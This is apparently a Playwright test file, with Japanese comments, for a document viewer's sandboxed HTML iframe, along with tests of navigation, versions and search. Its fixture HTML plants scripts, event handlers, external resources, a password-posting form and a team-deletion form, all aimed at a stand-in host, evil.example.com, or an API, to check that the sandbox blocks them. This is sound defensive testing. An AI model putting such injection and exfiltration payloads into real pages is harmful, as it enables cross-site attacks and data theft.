import { readFileSync } from "node:fs";
import { expect, type Page, test } from "@playwright/test";
import { showDocumentList } from "./support/document-panel.ts";
import { listOf, type LocalWorld, newWorld, serveLocal } from "./support/local-server.ts";
import { signIn, stubNetwork } from "./support/network.ts";
import { paneled } from "./support/panel.ts";

// 文書ビューア（docs/nd-factory/detail/documents.md）の HTML の描画・版・検索。枠の隔離は、本物のブラウザーでだけ確かめられる

type Row = Record<string, unknown>;
const PROJECT = "prj_01935b4e-7c2a-7d10-8f3e-00000000a011";
const COMMIT = "0123456789abcdef0123456789abcdef01234567";
const PATH = "docs/site/index.html";
const DOCS = `/p/${PROJECT}/docs?repo=acme/web`;

// スクリプト・フォーム・外の資源・親のページへの操作を仕込んだ HTML。どれも https://evil.example.com へ知らせようとする
const EVIL = "https://evil.example.com";
const HTML = `<!doctype html><html lang="ja"><head><title>構成</title>
<meta http-equiv="refresh" content="0;url=${EVIL}/refresh">
<base href="${EVIL}/base/">
<link rel="stylesheet" href="${EVIL}/style.css">
<style>h1 { color: rgb(1, 2, 3); } @import url("${EVIL}/import.css"); body { background: url("${EVIL}/bg.png"); }</style>
<script>parent.__reached = "script"; fetch("${EVIL}/script");</script>
</head><body onload="fetch('${EVIL}/onload')">
<h1 id="top">構成の題</h1>
<nav><a href="#last">終わりへ</a> <a href="other.html">ほかの文書</a> <a href="https://example.com/outer">外</a>
<a href="javascript:void(top.__reached = 'javascript')">罠</a></nav>
<img src="${EVIL}/image.png" onerror="parent.__reached = 'onerror'">
<iframe src="${EVIL}/frame"></iframe><object data="${EVIL}/object"></object><embed src="${EVIL}/embed">
<svg width="10" height="10" onload="parent.__reached = 'svg'"><script>parent.__reached = "svg-script"</script><image href="${EVIL}/svg.png" /></svg>
<form action="${EVIL}/form" method="post"><input name="password"><button>送る</button></form>
<form action="https://api.example.com/v1/teams/delete" method="post"><button>消す</button></form>
<table><tr>${"<td>幅の広い表の値</td>".repeat(30)}</tr></table>
${"<p>段落</p>".repeat(80)}
<h2 id="last">終わりの見出し</h2>
</body></html>`;

const entry = (path: string, title: string, over: Row = {}): Row => ({ kind: "document", depth: 0, title, path, format: path.endsWith(".html") ? "html" : "markdown", size: 100, listed: true, changed: false, ...over });

function worldOf(set: Row, body: Row): LocalWorld {
  const shared = { project_id: PROJECT, repository: "acme/web", commit: COMMIT };
  return newWorld({
    replies: {
      "repositories.list": listOf([{ repo_id: "repo_01935b4e-7c2a-7d10-8f3e-00000000a021", project_id: PROJECT, github_repo: "acme/web", primary: true, added_at: "2026-01-01T00:00:00.000Z", doc_branch: null, doc_paths: ["docs"] }]),
      "documents.list": listOf([{ ...shared, branch: "main", committed_at: "2026-01-02T03:04:05.000Z", pull_request: null, outline_errors: [], truncated: false, untitled: 0, ...set }]),
      "documents.get": { ok: true, item: { ...shared, ...body } },
    },
  });
}

async function open(page: Page, world: LocalWorld, path: string): Promise<void> {
  await stubNetwork(page, { loginReady: true, finishLogin: true });
  await serveLocal(page, world);
  await signIn(page, path);
}

// ネットワークまで届いた要求の URL。CSP が止めた要求は、ここまで来ない
async function outgoing(page: Page): Promise<string[]> {
  const urls: string[] = [];
  await page.route(/evil\.example\.com|teams\/delete/, (route) => {
    urls.push(route.request().url());
    return route.abort();
  });
  return urls;
}

const openHtml = async (page: Page) => {
  const world = worldOf({ documents: [entry(PATH, "構成"), entry("docs/site/other.html", "ほか")] }, { path: PATH, format: "html", text: HTML });
  await open(page, world, `${DOCS}&path=${PATH}`);
  const body = page.frameLocator("iframe.nd-docs-html");
  await expect(body.getByRole("heading", { name: "構成の題" })).toBeVisible();
  return { world, body };
};

const reached = (page: Page) => page.evaluate(() => (window as unknown as { __reached?: string }).__reached);

test("HTML を見た目のまま描き、仕込んだスクリプト・フォーム・外の資源は、どれも動かず届かない", async ({ page }) => {
  await page.emulateMedia({ colorScheme: "dark" });
  const { body } = await openHtml(page);
  // 暗い配色でも、背景を書かない HTML は白の上に描く
  await expect(page.locator("iframe.nd-docs-html")).toHaveCSS("background-color", "rgb(255, 255, 255)");
  // ページの差し替えより先に当たるよう、後から足して開き直す
  const urls = await outgoing(page);
  await page.reload();
  await expect(body.getByRole("heading", { name: "構成の題" })).toHaveCSS("color", "rgb(1, 2, 3)");
  await body.getByRole("button", { name: "送る" }).click();
  await body.getByRole("button", { name: "消す" }).click();
  await body.getByText("罠").click();
  // 枠の中を動かした後も、枠は文書のまま、フロントも元のまま
  await expect(body.getByRole("heading", { name: "構成の題" })).toBeAttached();
  await expect(page).toHaveURL(/\/docs\?/);
  expect(await reached(page)).toBeUndefined();
  // 仕込んだ送り先（外と API）はどれも urls が見る。フロントも自分で API を呼ぶので、呼び出しの件数では比べない
  expect(urls).toEqual([]);
});

test("HTML の枠はフロントと別の origin で、Cookie・ストレージ・API・フロントの DOM に届かない", async ({ page }) => {
  await openHtml(page);
  const element = page.locator("iframe.nd-docs-html");
  expect(await element.getAttribute("sandbox")).not.toMatch(/allow-(scripts|same-origin|forms)/);
  const frame = await (await element.elementHandle())!.contentFrame();
  // 枠の中で、ブラウザーの外から試す。文書のスクリプトが動いたとしても届かないことを見る
  const open = await frame!.evaluate(() => {
    const tries: Record<string, () => unknown> = {
      cookie: () => document.cookie,
      localStorage: () => localStorage.length,
      sessionStorage: () => sessionStorage.length,
      parent: () => parent.document.title,
    };
    return Object.entries(tries).flatMap(([name, attempt]) => {
      try {
        attempt();
        return [name];
      } catch {
        return [];
      }
    });
  });
  expect(open).toEqual([]);
  expect(await frame!.evaluate(() => fetch("https://api.example.com/v1/projects/list", { method: "POST", body: "[]" }).then(() => "reached", () => "blocked"))).toBe("blocked");
});

test("HTML の中の目次は枠の中で送り、ほかの文書はページで開き、外のリンクは新しいタブで開く", async ({ page }) => {
  await page.context().route("https://example.com/**", (route) => route.fulfill({ body: "外" }));
  const { body } = await openHtml(page);
  await body.getByRole("link", { name: "終わりへ" }).click();
  // 狭い幅では、枠の下の端が画面の外にある
  await page.locator("iframe.nd-docs-html").evaluate((element) => element.scrollIntoView({ block: "end" }));
  await expect(body.getByRole("heading", { name: "終わりの見出し" })).toBeInViewport();
  const popup = page.waitForEvent("popup");
  await body.getByRole("link", { name: "外" }).click();
  expect((await popup).url()).toBe("https://example.com/outer");
  await body.getByRole("link", { name: "ほかの文書" }).click();
  await expect(page).toHaveURL(new RegExp(`path=${encodeURIComponent("docs/site/other.html")}`));
});

test("HTML のソースへ切り替えて読める", async ({ page }) => {
  await openHtml(page);
  await page.getByRole("button", { name: "ソース" }).click();
  await expect(page.locator(".nd-docs-body")).toContainText('<h1 id="top">構成の題</h1>');
  await expect(page.locator("iframe.nd-docs-html")).toHaveCount(0);
  await page.getByRole("button", { name: "表示", exact: true }).click();
  await expect(page.locator("iframe.nd-docs-html")).toBeVisible();
});

test("HTML が読める幅で出て、幅の広い表があっても画面は横にはみ出さない", async ({ page }, info) => {
  await openHtml(page);
  const box = (await page.locator("iframe.nd-docs-html").boundingBox())!;
  if (info.project.name === "desktop") expect(box.width).toBeGreaterThanOrEqual(880);
  if (info.project.name === "phone") expect(box.width).toBeGreaterThanOrEqual(320);
  expect(box.height).toBeGreaterThanOrEqual(380);
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)).toBe(true);
});

test("設計の承認から Pull Request の版の文書を開き、戻ると承認へ帰る", async ({ page }) => {
  const samples = JSON.parse(readFileSync(new URL("../../../packages/contracts/generated/dummy/approvals.get.json", import.meta.url), "utf8")) as { normal: { item: Row }[] };
  const design = samples.normal.map((sample) => sample.item).find((item) => item["gate"] === "design")!;
  const world = worldOf(
    { project_id: design["project_id"], branch: null, pull_request: { number: 36, from_fork: false, changes_truncated: false }, documents: [entry("docs/a.md", "要求"), entry("docs/design.md", "設計", { changed: true })] },
    { project_id: design["project_id"], path: "docs/design.md", format: "markdown", text: "# 直した設計\n" },
  );
  world.replies["approvals.get"] = { ok: true, item: { ...design, place: null, pull_request: { url: "https://github.com/acme/web/pull/36", github: null } } };
  const approval = `/p/${String(design["project_id"])}/approvals/${String(design["approval_id"])}`;
  await open(page, world, approval);
  await page.getByRole("link", { name: "この Pull Request の文書を読む" }).click();
  await expect(page.locator(".nd-docs-body")).toContainText("直した設計");
  await expect(page.locator(".nd-docs-version")).toContainText("Pull Request #36");
  // 一覧の「共有文書」の節も documents.list を呼ぶので、リポジトリの文書の読み出しだけを見る
  expect(world.calls.find((call) => call.name === "documents.list" && call.item["repository"] !== "shared_documents")?.item).toMatchObject({ repository: "acme/web", ref: "pr:36" });
  await page.goBack();
  // 640 px 以上では、承認待ちの詳細の URL にそろう
  await expect(page).toHaveURL(paneled(page.viewportSize()!) ? `/approvals?item=approval%3A${String(design["approval_id"])}` : approval);
  await expect(page.locator("[data-material]")).toBeVisible();
});

test("版を選び、その版の文書を検索して開ける", async ({ page }, info) => {
  const world = worldOf({ branch: null, documents: [entry("docs/a.md", "要求")] }, { path: "docs/a.md", format: "markdown", text: "# 要求の題\n" });
  world.replies["documents.search"] = {
    ok: true,
    item: { project_id: PROJECT, repository: "acme/web", commit: COMMIT, matches: [{ title: "要求", path: "docs/a.md", format: "markdown", excerpt: { before: "前の", hit: "要求", after: "の後" } }], truncated: false, unsearched: 0 },
  };
  await open(page, world, DOCS);
  await expect(page.locator(".nd-docs")).toBeAttached();
  await showDocumentList(page);
  // 一覧の「リポジトリの文書」の節
  const list = page.getByRole("navigation", { name: "文書の一覧" }).locator('[data-section="repository"]');
  await expect(list).toBeVisible();
  await list.getByText("バージョンを選ぶ").click();
  await list.getByLabel("指定方法").selectOption("tag");
  await list.getByLabel("タグの名前").fill("v1.0");
  await list.getByRole("button", { name: "このバージョンを読む" }).click();
  await expect(page).toHaveURL(/ref=tag%3Av1\.0/);
  await expect(page.locator(".nd-docs-version")).toContainText("v1.0");
  await showDocumentList(page);
  await list.getByLabel("このバージョンの文書を検索").fill("要求");
  await list.getByRole("button", { name: "検索", exact: true }).click();
  await expect(list.locator("mark")).toHaveText("要求");
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)).toBe(true);
  await list.locator(".nd-docs-match").click();
  await expect(page.locator(".nd-docs-body")).toContainText("要求の題");
  if (info.project.name === "phone") await expect(list).toBeHidden();
});
